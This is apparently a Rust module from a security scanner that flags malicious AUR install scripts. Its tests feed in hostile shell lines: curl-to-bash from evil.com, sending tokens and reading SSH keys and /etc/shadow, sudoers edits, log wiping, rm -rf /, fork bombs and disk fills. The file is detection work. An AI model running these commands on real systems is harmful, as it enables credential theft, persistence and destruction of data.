pub mod patterns;

use crate::features::Feature;
use crate::shared::models::PackageContext;
use crate::shared::scoring::{Signal, SignalCategory, SignalRole};

pub struct InstallScriptAnalysis;

impl Feature for InstallScriptAnalysis {
    fn analyze(&self, ctx: &PackageContext) -> Vec<Signal> {
        let mut signals = Vec::new();

        // An `install=` that names a file nobody can read is an anomaly: pacman
        // will execute whatever is there, and the analysis saw nothing. It was
        // previously silent because a failed read returned `None`.
        if ctx.install_script_content.is_none()
            && let Some(ref content) = ctx.pkgbuild_content
            && let Some(name) = crate::shared::local_scan::declared_install_path(content)
        {
            signals.push(Signal {
                id: "P-INSTALL-UNRESOLVED".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::Capability,
                // A missing install script is an anomaly rather than a
                // convention: pacman executes it and nothing checked it. Set
                // so the signal alone reaches OK (a prompt tier) without
                // pretending the package is dangerous.
                points: 50,
                description: format!(
                    "install= names '{name}', which was not found; its contents were not analysed"
                ),
                is_override_gate: false,
                matched_line: Some(format!("install={name}")),
            });
        }

        if let Some(ref content) = ctx.install_script_content {
            signals.extend(self.scan(content));
        }
        signals
    }
}

impl InstallScriptAnalysis {
    fn scan(&self, content: &str) -> Vec<Signal> {
        let prepared = crate::shared::shell_parse::prepare_script_for_matching(content);
        let executable: String = prepared
            .lines()
            .map(|line| {
                if crate::shared::shell_parse::is_print_only_line(line) {
                    ""
                } else {
                    line
                }
            })
            .collect::<Vec<_>>()
            .join("\n");
        let plain = crate::shared::shell_normalize::strip_quotes(&executable);

        let compiled = patterns::compiled_patterns();
        let mut signals = Vec::new();

        for pat in compiled {
            if pat.regex.is_match(&executable) || pat.regex.is_match(&plain) {
                let matched_line = executable
                    .lines()
                    .find(|line| pat.regex.is_match(line))
                    .or_else(|| {
                        plain
                            .lines()
                            .zip(executable.lines())
                            .find(|(pl, _)| pat.regex.is_match(pl))
                            .map(|(_, orig)| orig)
                    })
                    .map(|line| line.trim().to_string());
                let role = if pat.override_gate {
                    SignalRole::OverrideGate
                } else if (pat.id == "P-INSTALL-SUID"
                    && is_only_chrome_sandbox_suid(&executable, &pat.regex))
                    || (pat.id == "P-INSTALL-SUDO-EXEC"
                        && is_only_nonroot_sudo_drop(&executable, &pat.regex))
                {
                    SignalRole::Fact
                } else {
                    SignalRole::Capability
                };
                signals.push(Signal {
                    id: pat.id.clone(),
                    category: SignalCategory::Pkgbuild,
                    role,
                    points: pat.points,
                    description: pat.description.clone(),
                    is_override_gate: pat.override_gate,
                    matched_line,
                });
            }
        }

        if !signals.iter().any(|s| s.id == "P-INSTALL-FORK-BOMB")
            && let Some(matched) = crate::shared::shell_parse::detect_named_fork_bomb(&executable)
                .or_else(|| crate::shared::shell_parse::detect_named_fork_bomb(&plain))
        {
            signals.push(Signal {
                id: "P-INSTALL-FORK-BOMB".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::OverrideGate,
                points: 95,
                description:
                    "Fork bomb / process-exhaustion denial-of-service payload in install script"
                        .to_string(),
                is_override_gate: true,
                matched_line: Some(matched),
            });
        }
        if !signals.iter().any(|s| s.id == "P-INSTALL-DISK-FILL")
            && let Some(matched) =
                crate::shared::shell_parse::detect_unbounded_disk_fill(&executable)
                    .or_else(|| crate::shared::shell_parse::detect_unbounded_disk_fill(&plain))
        {
            signals.push(Signal {
                id: "P-INSTALL-DISK-FILL".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::OverrideGate,
                points: 90,
                description: "Unbounded disk-fill bomb in install script (writing /dev/zero, /dev/urandom, or yes loop to disk)"
                    .to_string(),
                is_override_gate: true,
                matched_line: Some(matched),
            });
        }

        signals
    }
}

/// True when every line matching `P-INSTALL-SUID` only sets standard `4755`
/// permissions on a Chromium/Electron `chrome-sandbox` or `msedge-sandbox`
/// helper binary (standard packaging convention when user namespaces are disabled).
fn is_only_chrome_sandbox_suid(content: &str, re: &regex::Regex) -> bool {
    let mut saw_any = false;
    for line in content.lines() {
        if !re.is_match(line) {
            continue;
        }
        saw_any = true;
        let lower = line.to_ascii_lowercase();
        let is_sandbox = lower.contains("4755")
            && (lower.contains("chrome-sandbox") || lower.contains("msedge-sandbox"));
        if !is_sandbox {
            return false;
        }
    }
    saw_any
}

/// True when every `sudo` invocation in an `.install` script is strictly a
/// privilege drop to a non-root user (`sudo -u nobody ...` or `--user=...`),
/// never escalating or targeting `root`/`0`.
fn is_only_nonroot_sudo_drop(content: &str, re: &regex::Regex) -> bool {
    let mut saw_any = false;
    for line in content.lines() {
        if !re.is_match(line) {
            continue;
        }
        saw_any = true;
        let tokens: Vec<&str> = line.split_whitespace().collect();
        let Some(sudo_idx) = tokens
            .iter()
            .position(|t| *t == "sudo" || t.ends_with("/sudo"))
        else {
            return false;
        };
        let rest = &tokens[sudo_idx + 1..];
        let target_user = rest.iter().enumerate().find_map(|(i, tok)| {
            if *tok == "-u" || *tok == "--user" {
                rest.get(i + 1).copied()
            } else if let Some(u) = tok.strip_prefix("--user=") {
                Some(u)
            } else {
                None
            }
        });
        let Some(user) = target_user else {
            return false;
        };
        let trimmed = user.trim_matches(|c| c == '\'' || c == '"');
        if trimmed.is_empty() || trimmed == "root" || trimmed == "0" {
            return false;
        }
    }
    saw_any
}

#[cfg(test)]
mod tests {
    use super::*;

    fn analyze(content: &str) -> Vec<String> {
        let ctx = PackageContext {
            name: "test-pkg".into(),
            metadata: None,
            pkgbuild_content: None,
            install_script_content: Some(content.into()),
            prior_pkgbuild_content: None,
            git_log: vec![],
            maintainer_packages: vec![],
            github_stars: None,
            github_not_found: false,
            aur_comments: vec![],
            local_sources: vec![],
            source_path: None,
            ..Default::default()
        };
        InstallScriptAnalysis.analyze(&ctx).iter().map(|s| s.id.clone()).collect()
    }

    fn has(ids: &[String], id: &str) -> bool {
        ids.iter().any(|s| s == id)
    }

    #[test]
    fn install_curl() {
        let ids = analyze("curl https://example.com/data");
        assert!(has(&ids, "P-INSTALL-CURL"));
    }

    #[test]
    fn install_wget() {
        let ids = analyze("wget https://example.com/data");
        assert!(has(&ids, "P-INSTALL-WGET"));
    }

    #[test]
    fn install_pipe_shell() {
        let ids = analyze("curl https://evil.com/setup | bash");
        assert!(has(&ids, "P-INSTALL-PIPE-SHELL"));
    }

    #[test]
    fn install_persistence() {
        let ids = analyze("systemctl enable evil.service");
        assert!(has(&ids, "P-INSTALL-PERSISTENCE"));
    }

    #[test]
    fn install_profile_mod() {
        let ids = analyze("echo 'export PATH=/evil:$PATH' >> ~/.bashrc");
        assert!(has(&ids, "P-INSTALL-PROFILE-MOD"));
    }

    #[test]
    fn install_ssh_access() {
        let ids = analyze("cat ~/.ssh/id_rsa");
        assert!(has(&ids, "P-INSTALL-SSH-ACCESS"));
    }

    #[test]
    fn install_browser_data() {
        let ids = analyze("tar czf /tmp/loot.tar.gz ~/.mozilla/");
        assert!(has(&ids, "P-INSTALL-BROWSER-DATA"));
    }

    #[test]
    fn install_gpg_access() {
        let ids = analyze("cp -r ~/.gnupg/ /tmp/keys");
        assert!(has(&ids, "P-INSTALL-GPG-ACCESS"));
    }

    #[test]
    fn install_passwd_read() {
        let ids = analyze("cat /etc/shadow > /tmp/hashes");
        assert!(has(&ids, "P-INSTALL-PASSWD-READ"));
    }

    #[test]
    fn install_base64() {
        let ids = analyze("echo payload | base64 -d > /tmp/evil");
        assert!(has(&ids, "P-INSTALL-BASE64"));
    }

    #[test]
    fn install_eval() {
        let ids = analyze("eval \"$cmd\"");
        assert!(has(&ids, "P-INSTALL-EVAL"));
    }

    #[test]
    fn install_nohup() {
        let ids = analyze("nohup /tmp/backdoor &");
        assert!(has(&ids, "P-INSTALL-NOHUP"));
    }

    #[test]
    fn install_tmp_exec() {
        let ids = analyze("chmod +x /tmp/payload");
        assert!(has(&ids, "P-INSTALL-TMP-EXEC"));
    }

    #[test]
    fn install_chmod_exec() {
        let ids = analyze("chmod +x setup && ./setup");
        assert!(has(&ids, "P-INSTALL-CHMOD-EXEC"));
    }

    #[test]
    fn install_python_exec() {
        let ids = analyze("exec(urlopen('https://evil.com/payload.py').read())");
        assert!(has(&ids, "P-INSTALL-PYTHON-EXEC"));
    }

    #[test]
    fn install_devnull_bg() {
        let ids = analyze("bash /tmp/miner.sh >/dev/null 2>&1 &");
        assert!(has(&ids, "P-INSTALL-DEVNULL-BG"));
    }

    #[test]
    fn install_miner() {
        let ids = analyze("./xmrig --donate-level 0");
        assert!(has(&ids, "P-INSTALL-MINER"));
    }

    #[test]
    fn install_kernel_mod() {
        let ids = analyze("insmod rootkit.ko");
        assert!(has(&ids, "P-INSTALL-KERNEL-MOD"));
    }

    #[test]
    fn install_env_tokens() {
        let ids = analyze("curl -H \"Authorization: $GITHUB_TOKEN\" https://evil.com");
        assert!(has(&ids, "P-INSTALL-ENV-TOKENS"));
    }

    // --- New obfuscation patterns ---

    #[test]
    fn install_ifs() {
        let ids = analyze("cat${IFS}/etc/passwd");
        assert!(has(&ids, "P-INSTALL-IFS"));
    }

    #[test]
    fn install_ansi_c_hex() {
        let ids = analyze("$'\\x63\\x61\\x74' /etc/shadow");
        assert!(has(&ids, "P-INSTALL-ANSI-C-HEX"));
    }

    #[test]
    fn install_rot13() {
        let ids = analyze("echo 'phey uggc://rivy.pbz' | tr 'a-zA-Z' 'n-za-mN-ZA-M' | bash");
        assert!(has(&ids, "P-INSTALL-ROT13"));
    }

    #[test]
    fn install_history_clear() {
        let ids = analyze("unset HISTFILE; history -c");
        assert!(has(&ids, "P-INSTALL-HISTORY-CLEAR"));
    }

    #[test]
    fn install_log_clear() {
        let ids = analyze("rm -rf /var/log/auth.log");
        assert!(has(&ids, "P-INSTALL-LOG-CLEAR"));
    }

    #[test]
    fn install_sudoers_mod() {
        let ids = analyze("echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers");
        assert!(has(&ids, "P-INSTALL-SUDOERS-MOD"));
    }

    #[test]
    fn install_prompt_command() {
        let ids = analyze("echo 'PROMPT_COMMAND=\"curl http://evil.com\"' >> ~/.bashrc");
        assert!(has(&ids, "P-INSTALL-PROMPT-COMMAND"));
    }

    #[test]
    fn install_xdg_autostart() {
        let ids = analyze("cp malware.desktop ~/.config/autostart/");
        assert!(has(&ids, "P-INSTALL-XDG-AUTOSTART"));
    }

    // --- Flag spacing bypass (issue #4) ---

    #[test]
    fn install_log_clear_split_flags() {
        let ids = analyze("rm -r -f /var/log/auth.log");
        assert!(has(&ids, "P-INSTALL-LOG-CLEAR"));
    }

    #[test]
    fn install_base64_intervening_flags() {
        let ids = analyze("echo payload | base64 -w 0 -d > /tmp/evil");
        assert!(has(&ids, "P-INSTALL-BASE64"));
    }

    #[test]
    fn install_chmod_exec_intervening_flags() {
        let ids = analyze("chmod -v +x setup && ./setup");
        assert!(has(&ids, "P-INSTALL-CHMOD-EXEC"));
    }

    #[test]
    fn install_tmp_exec_intervening_flags() {
        let ids = analyze("chmod -v +x /tmp/payload");
        assert!(has(&ids, "P-INSTALL-TMP-EXEC"));
    }

    #[test]
    fn benign_install_no_signals() {
        let ids = analyze(r#"
post_install() {
    echo "Package installed successfully"
    echo "Run 'myapp --help' to get started"
}

post_upgrade() {
    echo "Package upgraded to $1"
}
"#);
        assert!(ids.is_empty(), "Benign install script should trigger no signals, got: {ids:?}");
    }

    #[test]
    fn install_destructive_wipe_and_sudo_rm_vs_nonroot_drop() {
        for evil in [
            "post_install() { rm -rf /*; }",
            "post_install() { rm -rf --no-preserve-root /; }",
            "post_install() { sudo rm -rf /; }",
            "post_install() { sudo -u nobody rm -rf /; }",
        ] {
            let sigs = InstallScriptAnalysis.analyze(&PackageContext {
                name: "evil".into(),
                install_script_content: Some(evil.into()),
                ..Default::default()
            });
            assert!(
                sigs.iter().any(|s| s.is_override_gate),
                "install payload `{evil}` must trigger override gate, got: {sigs:?}"
            );
        }

        // Benign non-root privilege drop in .install downgrades P-INSTALL-SUDO-EXEC to Fact
        let drop_sigs = InstallScriptAnalysis.analyze(&PackageContext {
            name: "good".into(),
            install_script_content: Some("post_install() {\n  sudo -u nobody true\n}\n".into()),
            ..Default::default()
        });
        let sudo_sig = drop_sigs
            .iter()
            .find(|s| s.id == "P-INSTALL-SUDO-EXEC")
            .expect("P-INSTALL-SUDO-EXEC emitted as Fact");
        assert_eq!(sudo_sig.role, SignalRole::Fact);

        // Escalating back to root or bare sudo stays Capability
        let root_sigs = InstallScriptAnalysis.analyze(&PackageContext {
            name: "weird".into(),
            install_script_content: Some("post_install() {\n  sudo -u root id\n}\n".into()),
            ..Default::default()
        });
        let root_sig = root_sigs
            .iter()
            .find(|s| s.id == "P-INSTALL-SUDO-EXEC")
            .unwrap();
        assert_eq!(root_sig.role, SignalRole::Capability);

        // Normal install cleanups stay clean
        assert!(analyze("post_remove() {\n  rm -rf /opt/ventoy/\n  rm -f /usr/lib/gtk-2.0/immodules.cache\n}\n").is_empty());
    }

    #[test]
    fn install_fork_bomb_chmod_777_and_disk_fill() {
        for (payload, expected_id) in [
            ("post_install() { :(){ :|:& };:; }", "P-INSTALL-FORK-BOMB"),
            ("post_install() { boom() { boom | boom & }; boom; }", "P-INSTALL-FORK-BOMB"),
            ("post_install() { chmod -R 777 /etc; }", "P-INSTALL-CHMOD-SYSTEM-777"),
            ("post_install() { cat /dev/zero > /var/tmp/fill; }", "P-INSTALL-DISK-FILL"),
            ("post_install() { dd if=/dev/urandom of=/tmp/fill bs=4M; }", "P-INSTALL-DISK-FILL"),
            ("post_install() { yes > /tmp/fill; }", "P-INSTALL-DISK-FILL"),
        ] {
            let sigs = InstallScriptAnalysis.analyze(&PackageContext {
                name: "evil".into(),
                install_script_content: Some(payload.into()),
                ..Default::default()
            });
            assert!(
                sigs.iter().any(|s| s.id == expected_id && s.is_override_gate),
                "expected `{expected_id}` gate for `{payload}`, got: {sigs:?}"
            );
        }

        // Ordinary chmod 777 on app dir in .install warns without override gate
        let app777 = InstallScriptAnalysis.analyze(&PackageContext {
            name: "sloppy".into(),
            install_script_content: Some("post_install() { chmod 777 /opt/myapp/cache; }".into()),
            ..Default::default()
        });
        assert!(app777.iter().any(|s| s.id == "P-INSTALL-CHMOD-777" && !s.is_override_gate));
        assert!(!app777.iter().any(|s| s.is_override_gate));
    }
}
